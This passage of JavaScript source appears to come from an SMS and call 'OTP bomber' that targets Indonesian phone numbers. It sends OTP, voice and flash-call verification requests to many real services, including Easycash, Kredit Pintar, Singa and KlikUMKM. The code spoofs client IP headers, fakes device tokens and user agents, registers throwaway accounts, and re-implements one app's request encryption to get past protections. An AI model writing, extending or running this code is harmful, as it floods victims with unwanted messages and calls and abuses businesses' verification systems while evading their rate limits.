                            'X-Client-IP': spoofIP,
                            'CF-Connecting-IP': spoofIP,
                            'True-Client-IP': spoofIP,
                            'X-Originating-IP': spoofIP,
                            'X-Remote-IP': spoofIP,
                            'X-Remote-Addr': spoofIP
                        }
                    });
                }, (data, response) => {
                    if (response?.status === 200) return true;
                    if (data?.code === 0 || data?.success === true) return true;
                    return false;
                })
            },

            // YOGYA
            {
                name: 'YOGYA',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('62')) raw = '0' + raw.substring(2);
                    else if (raw.startsWith('0')) raw = raw;
                    else raw = '0' + raw;

                    let cookieJar = '';
                    const updateCookies = (resp) => {
                        const setCookie = resp.headers.get('set-cookie');
                        if (!setCookie) return;
                        setCookie.split(',').forEach(c => {
                            const parts = c.trim().split(';');
                            const [name, value] = parts[0].split('=');
                            if (name && value !== undefined) cookieJar += (cookieJar ? '; ' : '') + name + '=' + value;
                        });
                    };

                    const getResp = await fetchApi('https://www.yogyaonline.co.id/register', {
                        headers: {
                            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
                            'accept-language': getRandomAcceptLanguage(),
                            'user-agent': profile.userAgent
                        }
                    });
                    updateCookies(getResp);

                    const xsrfToken = cookieJar.match(/XSRF-TOKEN=([^;]+)/)?.[1];

                    const headers = {
                        'accept': 'application/json, text/plain, */*',
                        'accept-language': getRandomAcceptLanguage(),
                        'content-type': 'application/json;charset=UTF-8',
                        'origin': 'https://www.yogyaonline.co.id',
                        'referer': 'https://www.yogyaonline.co.id/register',
                        'user-agent': profile.userAgent,
                        'x-requested-with': 'XMLHttpRequest',
                        'cookie': cookieJar
                    };
                    if (xsrfToken) headers['x-xsrf-token'] = xsrfToken;

                    return fetchApi('https://www.yogyaonline.co.id/api/v1/send-otp', {
                        method: 'POST',
                        headers,
                        body: JSON.stringify({
                            phone_number: raw
                        })
                    });
                }, (data, response) => data?.status === true)
            },

            // PIDAWPIDAW
            {
                name: 'PIDAWPIDAW',
                handler: createApiHandler(async () => {
                    let cleanPhoneNumber = cleanPhone.replace(/\D/g, '');
                    if (cleanPhoneNumber.startsWith('62')) cleanPhoneNumber = cleanPhoneNumber.substring(2);
                    if (cleanPhoneNumber.startsWith('0')) cleanPhoneNumber = cleanPhoneNumber.substring(1);

                    const deviceId = Date.now() + Math.floor(Math.random() * 10000000000);

                    return fetchApi('https://pidaw-app.cx.byu.id/api/v3/user-service/v6/id/en-US/WEB/signin/otp', {
                        method: 'POST',
                        headers: {
                            'accept': 'application/json',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/json',
                            'origin': 'https://pidaw-webfront.cx.byu.id',
                            'referer': 'https://pidaw-webfront.cx.byu.id/',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'user-agent': profile.userAgent,
                            'x-deviceid': deviceId.toString()
                        },
                        body: JSON.stringify({
                            identifier: cleanPhoneNumber,
                            channel: 'web'
                        })
                    });
                }, (data) => data?.success === true)
            },

            // ERA DIGITAL
            {
                name: 'ERA DIGITAL',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('0')) raw = raw.substring(1);
                    else if (raw.startsWith('62')) raw = raw.substring(2);

                    const username = '0' + raw;

                    const tokenResp = await fetchApi('https://pordi.infradigital.io/api/client-token/', {
                        headers: {
                            'user-agent': profile.userAgent,
                            'Accept': 'application/json, text/plain, */*',
                            'Accept-Language': getRandomAcceptLanguage(),
                            'Referer': 'https://pordi.infradigital.io/phone/'
                        }
                    });
                    const clientToken = (await tokenResp.text()).trim();

                    const uuid1 = 'xxxxxxxx-xxxx-4xxx-yxxx-xxxxxxxxxxxx'.replace(/[xy]/g, c => {
                        const r = Math.random() * 16 | 0;
                        return (c === 'x' ? r : (r & 0x3 | 0x8)).toString(16);
                    });
                    const uuid2 = 'xxxxxxxx-xxxx-4xxx-yxxx-xxxxxxxxxxxx'.replace(/[xy]/g, c => {
                        const r = Math.random() * 16 | 0;
                        return (c === 'x' ? r : (r & 0x3 | 0x8)).toString(16);
                    });

                    return fetchApi('https://sg.infradigital.io/pordi-proxy-mr/v1/authentication/otp', {
                        method: 'POST',
                        headers: {
                            'user-agent': profile.userAgent,
                            'Accept': 'application/json, text/plain, */*',
                            'Accept-Language': getRandomAcceptLanguage(),
                            'Content-Type': 'application/json',
                            'X-IDN-WEB-PROXY-CLIENT-TOKEN': clientToken,
                            'X-IDN-CID': uuid1,
                            'Origin': 'https://pordi.infradigital.io',
                            'Referer': 'https://pordi.infradigital.io/'
                        },
                        body: JSON.stringify({
                            create_by: '',
                            full_name: '',
                            username: username,
                            session_id: uuid2,
                            login_type: 'sms',
                            otp: '',
                            sms_text: ''
                        })
                    });
                }, (data) => data?.status === 'OK')
            },

            // EASYCASH
            {
                name: 'EASYCASH',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('0')) raw = raw;
                    else if (raw.startsWith('62')) raw = '0' + raw.substring(2);
                    else raw = '0' + raw;

                    const randomIP = () => Array.from({length: 4}, () => Math.floor(Math.random() * 256)).join('.');
                    const randomDeviceToken = () => 'and_exp:' + Array.from({length: 16}, () => '0123456789abcdef'[Math.floor(Math.random() * 16)]).join('');

                    const blackbox = 'YqdEasyCashID/35313 (Linux; Android 10; samsung SM-G988N; ; EASYCASH_GOOGLEPLAY_ID)';
                    const fakeIP = randomIP();
                    const deviceToken = randomDeviceToken();

                    return fetchApi('https://loan.easycash.id/api/mobile/sendVerificationWithoutCaptcha', {
                        method: 'POST',
                        headers: {
                            'accept': 'application/json, text/plain, */*',
                            'accept-language': getRandomAcceptLanguage(),
                            'blackbox': blackbox,
                            'build': '35313',
                            'clienttype': 'WEB_ANDROID',
                            'content-type': 'application/json',
                            'origin': 'https://loan.easycash.id',
                            'platformtype': 'WEB',
                            'referer': 'https://loan.easycash.id/register-login',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'user-agent': profile.userAgent,
                            'X-Forwarded-For': fakeIP,
                            'X-Real-IP': fakeIP,
                            'X-Client-IP': fakeIP,
                            'CF-Connecting-IP': fakeIP,
                            'True-Client-IP': fakeIP,
                            'X-Originating-IP': fakeIP,
                            'X-Remote-IP': fakeIP,
                            'X-Remote-Addr': fakeIP,
                            'X-Forwarded-Host': 'loan.easycash.id',
                            'X-Forwarded-Proto': 'https',
                            'yqg-platform-device-token': deviceToken,
                            'yqg-platform-language': 'id',
                            'yqg-platform-sdk-type': 'IDN_YQD',
                            'sec-gpc': '1',
                            'dnt': '1'
                        },
                        body: JSON.stringify({
                            mobileNumber: raw,
                            notifType: 'SMS',
                            verificationPurpose: 'REGISTER_OR_LOGIN',
                            coolDownScene: 'H5'
                        })
                    });
                }, (data) => data?.status?.code === 0)
            },
        ],

        // Mode Call
        // ------------------------------------------------
        call: [

            // SPEEDCASH
            {
                name: 'SPEEDCASH',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('0')) raw = raw.substring(1);
                    else if (raw.startsWith('62')) raw = raw.substring(2);

                    const randomHex = (len) => Array.from({length: len}, () => '0123456789abcdef'[Math.floor(Math.random() * 16)]).join('');
                    const randomInt = (min, max) => Math.floor(Math.random() * (max - min + 1)) + min;
                    const generateUUID = () => 'xxxxxxxx-xxxx-4xxx-yxxx-xxxxxxxxxxxx'.replace(/[xy]/g, c => {
                        const r = Math.random() * 16 | 0;
                        return (c === 'x' ? r : (r & 0x3 | 0x8)).toString(16);
                    });

                    const userAgents = [
                        'YqdEasyCashID/38713 (Linux; Android 9; samsung SM-G988N; ; EASYCASH_GOOGLEPLAY_ID)',
                        'YqdEasyCashID/38713 (Linux; Android 10; samsung SM-G991B; ; EASYCASH_GOOGLEPLAY_ID)',
                        'YqdEasyCashID/38713 (Linux; Android 11; Pixel 5; ; EASYCASH_GOOGLEPLAY_ID)'
                    ];
                    const randomUserAgent = userAgents[Math.floor(Math.random() * userAgents.length)];
                    const deviceToken = 'and_exp:' + randomInt(1000000000000000, 9999999999999999);
                    const appsflyerId = Date.now() + '-' + randomInt(1000000000000000000, 9999999999999999999);

                    const body = new URLSearchParams({
                        mobileNumber: raw,
                        verificationPurpose: 'REGISTER_OR_LOGIN',
                        notifType: 'IVR'
                    });

                    return fetchApi('https://api.easycash.id/api/mobile/sendVerificationWithoutCaptcha', {
                        method: 'POST',
                        headers: {
                            'Host': 'api.easycash.id',
                            'Yqg-Platform-Package_name': 'com.fintopia.idnEasycash.google',
                            'Operationsysbuild': 'Build/PD1A.180720.030',
                            'Adjustid': generateUUID().replace(/-/g, ''),
                            'Platformtype': 'ANDROID',
                            'Appsflyerid': appsflyerId,
                            'Locale': 'in_ID',
                            'User-Agent': randomUserAgent,
                            'Yqg-Platform-Device-Token': deviceToken,
                            'Yqg-Platform-Terminal-Info': JSON.stringify({
                                activity: 'default', appChannel: 'fintopia', appName: 'easycash', appType: 'android',
                                appVersion: '38713', deviceKey: deviceToken, idfa: '', lang: 'java',
                                productName: 'easycash_android', productType: 'easycash', subAppChannel: 'default',
                                systemVersion: '9', terminalType: 'app'
                            }),
                            'Appinstanceid': generateUUID().replace(/-/g, ''),
                            'Yqg-Platform-Language': 'id',
                            'App-Current-Open-Time': String(Date.now()),
                            'Clienttype': 'NATIVE_ANDROID',
                            'Channel': 'EASYCASH_GOOGLEPLAY_ID',
                            'Build': '38713',
                            'Yqg-Platform-Sdk-Type': 'IDN_YQD',
                            'Yqg-Platform-Firebase-Token': `frmxodRAQtKeiiXdgFChwR:APA91b${randomHex(100)}`,
                            'Content-Type': 'application/x-www-form-urlencoded'
                        },
                        body: body.toString()
                    });
                }, (data) => data?.status?.code === 0 && data?.body === true)
            },

            // EASYCASH CALL
            {
                name: 'EASYCASH CALL',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('62')) raw = '0' + raw.substring(2);
                    else if (!raw.startsWith('0')) raw = '0' + raw;

                    const randomIP = () => `${Math.floor(Math.random()*255)+1}.${Math.floor(Math.random()*255)}.${Math.floor(Math.random()*255)}.${Math.floor(Math.random()*255)}`;
                    const randomXFF = () => {
                        const count = Math.floor(Math.random() * 3) + 1;
                        const ips = [];
                        for (let i = 0; i < count; i++) ips.push(randomIP());
                        return ips.join(', ');
                    };
                    const randomDeviceToken = () => 'webFakeToken-' + Array.from({length: 32}, () => '0123456789abcdef'[Math.floor(Math.random() * 16)]).join('');

                    const fakeIP = randomIP();
                    const xff = randomXFF();

                    let cookieJar = '';
                    const updateCookies = (resp) => {
                        const setCookie = resp.headers.get('set-cookie');
                        if (!setCookie) return;
                        setCookie.split(',').forEach(c => {
                            const parts = c.trim().split(';');
                            const [name, value] = parts[0].split('=');
                            if (name && value !== undefined) cookieJar += (cookieJar ? '; ' : '') + name + '=' + value;
                        });
                    };

                    const ua = 'Mozilla/5.0 (Linux; Android 10; M2006C3MG) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/107.0.0.0 Mobile Safari/537.36';

                    const getResp = await fetchApi('https://loan.easycash.id/register-login', {
                        headers: {
                            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9',
                            'accept-language': getRandomAcceptLanguage(),
                            'cache-control': 'max-age=0',
                            'sec-ch-ua': '"Chromium";v="107", "Not=A?Brand";v="24"',
                            'sec-ch-ua-mobile': '?1',
                            'sec-ch-ua-platform': '"Android"',
                            'sec-fetch-dest': 'document',
                            'sec-fetch-mode': 'navigate',
                            'sec-fetch-site': 'none',
                            'sec-fetch-user': '?1',
                            'upgrade-insecure-requests': '1',
                            'user-agent': ua,
                            'X-Forwarded-For': xff,
                            'X-Real-IP': fakeIP,
                            'X-Client-IP': fakeIP,
                            'CF-Connecting-IP': fakeIP,
                            'True-Client-IP': fakeIP,
                            'X-Originating-IP': fakeIP,
                            'X-Remote-IP': fakeIP,
                            'X-Remote-Addr': fakeIP
                        }
                    });
                    updateCookies(getResp);

                    const html = await getResp.text();
                    let blackbox = '';
                    const blackboxMatch1 = html.match(/window\._fmOpt\.blackbox\s*=\s*"([^"]+)"/);
                    const blackboxMatch2 = html.match(/blackbox\s*:\s*"([^"]+)"/);
                    if (blackboxMatch1) blackbox = blackboxMatch1[1];
                    else if (blackboxMatch2) blackbox = blackboxMatch2[1];
                    else blackbox = Array.from({length: 500}, () => 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_'[Math.floor(Math.random() * 64)]).join('');

                    const fakeIP2 = randomIP();
                    const xff2 = randomXFF();
                    const deviceToken2 = randomDeviceToken();

                    return fetchApi('https://loan.easycash.id/api/mobile/sendVerificationWithoutCaptcha', {
                        method: 'POST',
                        headers: {
                            'authority': 'loan.easycash.id',
                            'accept': 'application/json, text/plain, */*',
                            'accept-language': getRandomAcceptLanguage(),
                            'blackbox': blackbox,
                            'build': '35313',
                            'clienttype': 'WEB_ANDROID',
                            'content-type': 'application/json',
                            'origin': 'https://loan.easycash.id',
                            'platformtype': 'WEB',
                            'referer': 'https://loan.easycash.id/register-login',
                            'sec-ch-ua': '"Chromium";v="107", "Not=A?Brand";v="24"',
                            'sec-ch-ua-mobile': '?1',
                            'sec-ch-ua-platform': '"Android"',
                            'sec-fetch-dest': 'empty',
                            'sec-fetch-mode': 'cors',
                            'sec-fetch-site': 'same-origin',
                            'user-agent': ua,
                            'X-Forwarded-For': xff2,
                            'X-Real-IP': fakeIP2,
                            'X-Client-IP': fakeIP2,
                            'CF-Connecting-IP': fakeIP2,
                            'True-Client-IP': fakeIP2,
                            'X-Originating-IP': fakeIP2,
                            'X-Remote-IP': fakeIP2,
                            'X-Remote-Addr': fakeIP2,
                            'X-Forwarded-Host': 'loan.easycash.id',
                            'X-Forwarded-Proto': 'https',
                            'yqg-platform-device-token': deviceToken2,
                            'yqg-platform-language': 'id',
                            'yqg-platform-sdk-type': 'IDN_YQD',
                            'sec-gpc': '1',
                            'dnt': '1',
                            'cookie': cookieJar
                        },
                        body: JSON.stringify({
                            mobileNumber: raw,
                            notifType: 'IVR',
                            verificationPurpose: 'REGISTER_OR_LOGIN',
                            coolDownScene: 'H5'
                        })
                    });
                }, (data) => data?.status?.code === 0)
            },

            // MEMZO
            {
                name: 'MEMZO',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('62')) raw = raw.substring(2);
                    if (raw.startsWith('0')) raw = raw.substring(1);

                    const randomName = Array.from({length: 6}, () => 'abcdefghijklmnopqrstuvwxyz'[Math.floor(Math.random() * 26)]).join('');
                    const randomEmail = `${randomName}${Math.floor(Math.random() * 9000 + 1000)}@gmail.com`;
                    const randomPassword = Array.from({length: 12}, () => 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789'[Math.floor(Math.random() * 62)]).join('');

                    let cookieJar = '';
                    const updateCookies = (resp) => {
                        const setCookie = resp.headers.get('set-cookie');
                        if (!setCookie) return;
                        setCookie.split(',').forEach(c => {
                            const parts = c.trim().split(';');
                            const [name, value] = parts[0].split('=');
                            if (name && value !== undefined) cookieJar += (cookieJar ? '; ' : '') + name + '=' + value;
                        });
                    };

                    const loginResp = await fetchApi('https://live.memzo.ai/app/login', {
                        headers: {
                            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8',
                            'accept-language': getRandomAcceptLanguage(),
                            'user-agent': profile.userAgent
                        }
                    });
                    updateCookies(loginResp);

                    const body = new URLSearchParams({
                        contact: raw,
                        country_code: '62',
                        name: `yAh ${randomName}`,
                        email: randomEmail,
                        password: randomPassword,
                        is_wp: '0',
                        otp_channel: 'flashcall',
                        is_reset: '0',
                        token_available: '0',
                        captcha_token: ''
                    });

                    return fetchApi('https://live.memzo.ai/adminapp/src/controllers/login_signup_send_flash_call_otp.php', {
                        method: 'POST',
                        headers: {
                            'accept': 'application/json, text/javascript, */*; q=0.01',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
                            'origin': 'https://live.memzo.ai',
                            'referer': 'https://live.memzo.ai/app/login',
                            'user-agent': profile.userAgent,
                            'x-requested-with': 'XMLHttpRequest',
                            'cookie': cookieJar
                        },
                        body: body.toString()
                    });
                }, (data, response) => data?.error === false || response?.status === 200)
            },

            // SINGA CALL
            {
                name: 'SINGA CALL',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('0')) raw = '62' + raw.substring(1);
                    else if (!raw.startsWith('62')) raw = '62' + raw;

                    const devices = [
                        { model: 'SM-G991B', user_agent: 'Mozilla/5.0 (Linux; Android 11; SM-G991B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/108.0.0.0 Mobile Safari/537.36' },
                        { model: 'SM-G998B', user_agent: 'Mozilla/5.0 (Linux; Android 11; SM-G998B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/108.0.0.0 Mobile Safari/537.36' },
                        { model: 'SM-S908E', user_agent: 'Mozilla/5.0 (Linux; Android 12; SM-S908E) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/109.0.0.0 Mobile Safari/537.36' },
                        { model: 'SM-A536E', user_agent: 'Mozilla/5.0 (Linux; Android 12; SM-A536E) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/109.0.0.0 Mobile Safari/537.36' },
                        { model: 'M2006C3MG', user_agent: 'Mozilla/5.0 (Linux; Android 10; M2006C3MG) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/107.0.0.0 Mobile Safari/537.36' },
                        { model: 'M2101K6G', user_agent: 'Mozilla/5.0 (Linux; Android 11; M2101K6G) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/108.0.0.0 Mobile Safari/537.36' },
                        { model: 'CPH2219', user_agent: 'Mozilla/5.0 (Linux; Android 12; CPH2219) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/109.0.0.0 Mobile Safari/537.36' },
                        { model: 'V2135', user_agent: 'Mozilla/5.0 (Linux; Android 12; V2135) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/109.0.0.0 Mobile Safari/537.36' },
                        { model: 'RMX3363', user_agent: 'Mozilla/5.0 (Linux; Android 12; RMX3363) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/109.0.0.0 Mobile Safari/537.36' },
                        { model: 'Pixel 6', user_agent: 'Mozilla/5.0 (Linux; Android 12; Pixel 6) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/109.0.0.0 Mobile Safari/537.36' }
                    ];
                    const device = devices[Math.floor(Math.random() * devices.length)];

                    return fetchApi(`https://api102.singa.id/new/login/sendVoice?versionName=3.1.7&versionCode=317&model=${device.model}&systemVersion=11&platform=android&appsflyer_id=1782837652837-8277262844374358271`, {
                        method: 'POST',
                        headers: {
                            'Content-Type': 'application/json; charset=utf-8',
                            'User-Agent': device.user_agent,
                            'Accept': 'application/json',
                            'X-Requested-With': 'XMLHttpRequest'
                        },
                        body: JSON.stringify({
                            mobile_phone: raw,
                            type: 'mobile',
                            is_switchable: 1
                        })
                    });
                }, (data, response) => {
                    if (data?.success === true) return true;
                    if (data?.code === 200) return true;
                    if (data?.msg === 'Success') return true;
                    if (response?.status === 200) return true;
                    return false;
                })
            },

            // KREDIT PINTAR CALL
            {
                name: 'KREDIT PINTAR CALL',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('62')) raw = '0' + raw.substring(2);
                    else if (raw.startsWith('628')) raw = '0' + raw.substring(2);
                    else if (!raw.startsWith('0')) raw = '0' + raw;

                    const advUuid = 'xxxxxxxx-xxxx-4xxx-yxxx-xxxxxxxxxxxx'.replace(/[xy]/g, c => {
                        const r = Math.random() * 16 | 0;
                        return (c === 'x' ? r : (r & 0x3 | 0x8)).toString(16);
                    });

                    const headers = {
                        'Host': 'h.kreditpintar.com',
                        'Connection': 'keep-alive',
                        'sec-ch-ua': '"Google Chrome";v="147", "Not.A/Brand";v="8", "Chromium";v="147"',
                        'sec-ch-ua-mobile': '?1',
                        'sec-ch-ua-platform': 'Android',
                        'DNT': '1',
                        'User-Agent': 'Mozilla/5.0 (Linux; Android 10; M2006C3MG) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/147.0.0.0 Mobile Safari/537.36',
                        'Accept': 'application/json, text/plain, */*',
                        'Content-Type': 'application/json',
                        'Origin': 'https://h.kreditpintar.com',
                        'Referer': `https://h.kreditpintar.com/H5/code-step?m=${raw}`,
                        'Sec-Fetch-Site': 'same-origin',
                        'Sec-Fetch-Mode': 'cors',
                        'Sec-Fetch-Dest': 'empty',
                        'Accept-Encoding': 'gzip, deflate, br',
                        'Accept-Language': 'id',
                        'x-adv-uuid': advUuid,
                        'x-app-version': 'APPVERSION_NAME (9999)',
                        'x-os-type': 'WEB',
                        'x-user-agent': `Pintar-ID-Cash (WebAndroid; ; ; id) uuid/${advUuid} version/0.1.0`
                    };

                    return fetchApi('https://h.kreditpintar.com/api/auth/send-code?channel=H5&lang=id', {
                        method: 'POST',
                        headers,
                        body: JSON.stringify({
                            mobileNumber: raw,
                            type: 'VOICE'
                        })
                    });
                }, (data, response) => response?.status === 200 && data?.batchNo !== undefined)
            },

            // KLIKUMKM
            {
                name: 'KLIKUMKM',
                handler: createApiHandler(async () => {
                    const localPhone = cleanPhone.startsWith('62') ? '0' + cleanPhone.substring(2) : cleanPhone;

                    const arrayBufferToBase64 = (buffer) => {
                        const bytes = new Uint8Array(buffer);
                        let binary = '';
                        for (let i = 0; i < bytes.byteLength; i++) binary += String.fromCharCode(bytes[i]);
                        return btoa(binary);
                    };
                    const base64ToArrayBuffer = (base64) => {
                        const binary = atob(base64);
                        const buffer = new ArrayBuffer(binary.length);
                        const bytes = new Uint8Array(buffer);
                        for (let i = 0; i < binary.length; i++) bytes[i] = binary.charCodeAt(i);
                        return buffer;
                    };

                    const publicKeyPem = `-----BEGIN PUBLIC KEY-----
            MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEApcB386JZg4RwtfhXDbxE
            km4DuBkPbE2gAM1s1f9Iu5W5brPRgnGtnkyu4/oW9BoPyAG4rmvDg7k3JBX9WD+y
            iEMbjukTfXRvuQ7tWfhNYWrr8AShEkpo18P+P/JFDDdmqRrl+B+qXWs3ktmXh00I
            Hq5rZpqXtiTfIk6lr3pQzM49yeyikIiwCRsqUbk4KusaTBd46x1kQ6OVRBDdGIVp
            6nYMB5ZgQt2c6v2d96dLtuxATfbwpJzUJ/trAoHGX2SNGJxGmVKFN5fjtUiHSvmb
            MJuUTdUJ9WlimjCMoWpU0DdO+nMEPung5ASKWmBZtVYruLKPoBP3mCg5N91kEAGl
            GwIDAQAB
            -----END PUBLIC KEY-----`;

                    const importRsaKey = async (pem) => {
                        const pemContents = pem.replace('-----BEGIN PUBLIC KEY-----', '').replace('-----END PUBLIC KEY-----', '').replace(/\s/g, '');
                        const binaryDer = base64ToArrayBuffer(pemContents);
                        return await crypto.subtle.importKey('spki', binaryDer, { name: 'RSA-OAEP', hash: 'SHA-256' }, false, ['encrypt']);
                    };

                    const aesKey = crypto.getRandomValues(new Uint8Array(16));
                    const aesIv = crypto.getRandomValues(new Uint8Array(16));

                    const payload = { saluran: 'google_play', cara: 'voice_login', telepon: localPhone };
                    const payloadJson = JSON.stringify(payload);

                    const encryptAes = async (data, key, iv) => {
                        const cryptoKey = await crypto.subtle.importKey('raw', key, { name: 'AES-CBC' }, false, ['encrypt']);
                        const pad = (data) => {
                            const blockSize = 16;
                            const padding = blockSize - (data.length % blockSize);
                            const padded = new Uint8Array(data.length + padding);
                            padded.set(data);
                            for (let i = data.length; i < padded.length; i++) padded[i] = padding;
                            return padded;
                        };
                        const plaintext = new TextEncoder().encode(data);
                        const paddedPlaintext = pad(plaintext);
                        const ciphertext = await crypto.subtle.encrypt({ name: 'AES-CBC', iv }, cryptoKey, paddedPlaintext);
                        return new Uint8Array(ciphertext);
                    };

                    const encryptedPayload = await encryptAes(payloadJson, aesKey, aesIv);
                    const encryptedPayloadBase64 = arrayBufferToBase64(encryptedPayload.buffer);

                    const rsaKey = await importRsaKey(publicKeyPem);
                    const encryptRsa = async (data) => {
                        const encrypted = await crypto.subtle.encrypt({ name: 'RSA-OAEP' }, rsaKey, data);
                        return new Uint8Array(encrypted);
                    };

                    const encryptedAesKey = await encryptRsa(aesKey);
                    const encryptedAesIv = await encryptRsa(aesIv);

                    const requestBody = {
                        kunci: arrayBufferToBase64(encryptedAesKey.buffer),
                        vektor: arrayBufferToBase64(encryptedAesIv.buffer),
                        teks: encryptedPayloadBase64
                    };

                    const deviceModels = [
                        'samsungSM-OWFL2', 'samsungSM-GOXR7', 'samsungSM-MPWB4', 'samsungSM-DZGT0',
                        'samsungSM-NWZB5', 'samsungSM-XXFF1', 'samsungSM-SXOY9', 'samsungSM-LKYL8',
                        'samsungSM-YEIQ6', 'samsungSM-KMBH5', 'samsungSM-GZEV7', 'samsungSM-ULCQ0',
                        'samsungSM-BNCS7', 'samsungSM-CSZO8', 'samsungSM-OPYP4', 'samsungSM-NQLT1',
                        'samsungSM-ZTNP6', 'samsungSM-WGQD3', 'samsungSM-PRQE0', 'samsungSM-ONXZ7',
                        'samsungSM-KDLU8', 'samsungSM-SJUE9', 'samsungSM-CMSE0', 'samsungSM-KPLW4',
                        'samsungSM-IHDV4', 'samsungSM-JFHY1', 'samsungSM-EGKI4', 'samsungSM-WTUU6',
                        'samsungSM-YNAW2', 'samsungSM-GRWG8'
                    ];
                    const randomDevice = deviceModels[Math.floor(Math.random() * deviceModels.length)];

                    try {
                        const response = await fetchApi('https://api.klikumkm.co.id/api/indo/login/smsCode/request', {
                            method: 'POST',
                            headers: {
                                'Host': 'api.klikumkm.co.id',
                                'X-Aplikasinama': 'klikUMKM',
                                'X-Aplikasiversi': '2.4.0',
                                'Accept-Language': 'id',
                                'X-Aplikasijenis': '0',
                                'X-Aplikasiplatform': '0',
                                'X-Phonemodel': randomDevice,
                                'Content-Type': 'application/json;charset=utf-8',
                                'User-Agent': 'okhttp/4.12.0'
                            },
                            body: JSON.stringify(requestBody)
                        }, 10000);

                        const responseJson = await response.json();

                        const decryptAes = async (ciphertextBase64, key, iv) => {
                            const ciphertext = base64ToArrayBuffer(ciphertextBase64);
                            const cryptoKey = await crypto.subtle.importKey('raw', key, { name: 'AES-CBC' }, false, ['decrypt']);
                            const decrypted = await crypto.subtle.decrypt({ name: 'AES-CBC', iv }, cryptoKey, ciphertext);
                            const decryptedBytes = new Uint8Array(decrypted);
                            const paddingLength = decryptedBytes[decryptedBytes.length - 1];
                            if (paddingLength > 0 && paddingLength <= 16) {
                                return decryptedBytes.slice(0, decryptedBytes.length - paddingLength);
                            }
                            return decryptedBytes;
                        };

                        if (responseJson.teks) {
                            const decryptedBytes = await decryptAes(responseJson.teks, aesKey, aesIv);
                            const decryptedText = new TextDecoder().decode(decryptedBytes);
                            const decryptedData = JSON.parse(decryptedText);
                            const isSuccess = decryptedData && decryptedData.status === '0000';
                            return new Response(JSON.stringify({ success: isSuccess, data: decryptedData }), { status: response.status });
                        }
                        return new Response(JSON.stringify({ success: false, error: 'No teks field' }), { status: response.status });
                    } catch (err) {
                        return new Response(JSON.stringify({ success: false, error: err.message }), { status: 500 });
                    }
                }, (data) => data?.success === true)
            },

            // EASYCASH
            {
                name: 'EASYCASH',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    let localPhone;
                    if (raw.startsWith('0')) localPhone = raw;
                    else if (raw.startsWith('62')) localPhone = '0' + raw.substring(2);
                    else localPhone = '0' + raw;

                    const randomHex = (len) => Array.from({length: len}, () => '0123456789abcdef'[Math.floor(Math.random() * 16)]).join('');
                    const randomInt = (min, max) => Math.floor(Math.random() * (max - min + 1)) + min;
                    const generateUUID = () => 'xxxxxxxx-xxxx-4xxx-yxxx-xxxxxxxxxxxx'.replace(/[xy]/g, c => {
                        const r = Math.random() * 16 | 0;
                        return (c === 'x' ? r : (r & 0x3 | 0x8)).toString(16);
                    });

                    const userAgents = [
                        'YqdEasyCashID/38713 (Linux; Android 9; samsung SM-G988N; ; EASYCASH_GOOGLEPLAY_ID)',
                        'YqdEasyCashID/38713 (Linux; Android 10; samsung SM-G991B; ; EASYCASH_GOOGLEPLAY_ID)',
                        'YqdEasyCashID/38713 (Linux; Android 11; Pixel 5; ; EASYCASH_GOOGLEPLAY_ID)',
                        'YqdEasyCashID/38713 (Linux; Android 12; SM-G998B; ; EASYCASH_GOOGLEPLAY_ID)'
                    ];
                    const deviceTokens = [
                        'and_exp:36d47ba93feb6962',
                        'and_exp:' + randomInt(1000000000000000, 9999999999999999),
                        'and_exp:' + generateUUID().replace(/-/g, '').slice(0, 16)
                    ];

                    const randomUserAgent = userAgents[Math.floor(Math.random() * userAgents.length)];
                    const randomDeviceToken = deviceTokens[Math.floor(Math.random() * deviceTokens.length)];
                    const appsflyerId = Date.now() + '-' + randomInt(1000000000000000000, 9999999999999999999);

                    const body = new URLSearchParams({
                        mobileNumber: localPhone,
                        verificationPurpose: 'REGISTER_OR_LOGIN',
                        notifType: 'IVR'
                    });

                    return fetchApi('https://api.easycash.id/api/mobile/sendVerificationWithoutCaptcha', {
                        method: 'POST',
                        headers: {
